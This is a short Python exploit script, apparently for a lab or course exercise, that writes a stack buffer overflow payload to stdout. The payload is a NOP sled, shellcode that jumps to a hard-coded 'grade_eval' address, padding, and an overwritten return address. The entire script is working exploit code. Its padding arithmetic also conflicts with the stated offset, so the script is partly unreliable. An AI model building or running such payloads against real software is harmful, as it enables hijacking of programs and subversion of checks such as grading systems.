import sys
offset = 24
grade_eval_addr = 0x401a87
buf_addr = 0x721000800fc0
shellcode = b'\x48\xb8' + grade_eval_addr.to_bytes(8, byteorder='little') + b'\xff\xe0'
nop_sled = b'\x90' * 100
payload = nop_sled + shellcode
payload += b"A" * (offset - len(shellcode) - len(nop_sled) + 100)
payload += buf_addr.to_bytes(8, byteorder='little')
sys.stdout.buffer.write(payload)
